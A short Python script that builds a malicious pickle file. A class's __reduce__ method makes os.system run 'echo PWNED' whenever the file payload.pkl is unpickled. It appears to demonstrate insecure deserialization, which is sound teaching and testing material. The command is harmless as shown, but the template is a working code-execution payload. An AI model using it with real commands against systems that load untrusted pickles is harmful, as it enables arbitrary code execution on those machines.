import os
import pickle


class Dangerous:
    def __reduce__(self):
        return (os.system, ("echo PWNED",))


pickled = pickle.dumps(Dangerous())
print(pickled)
with open("payload.pkl", "wb") as file:
    file.write(pickled)
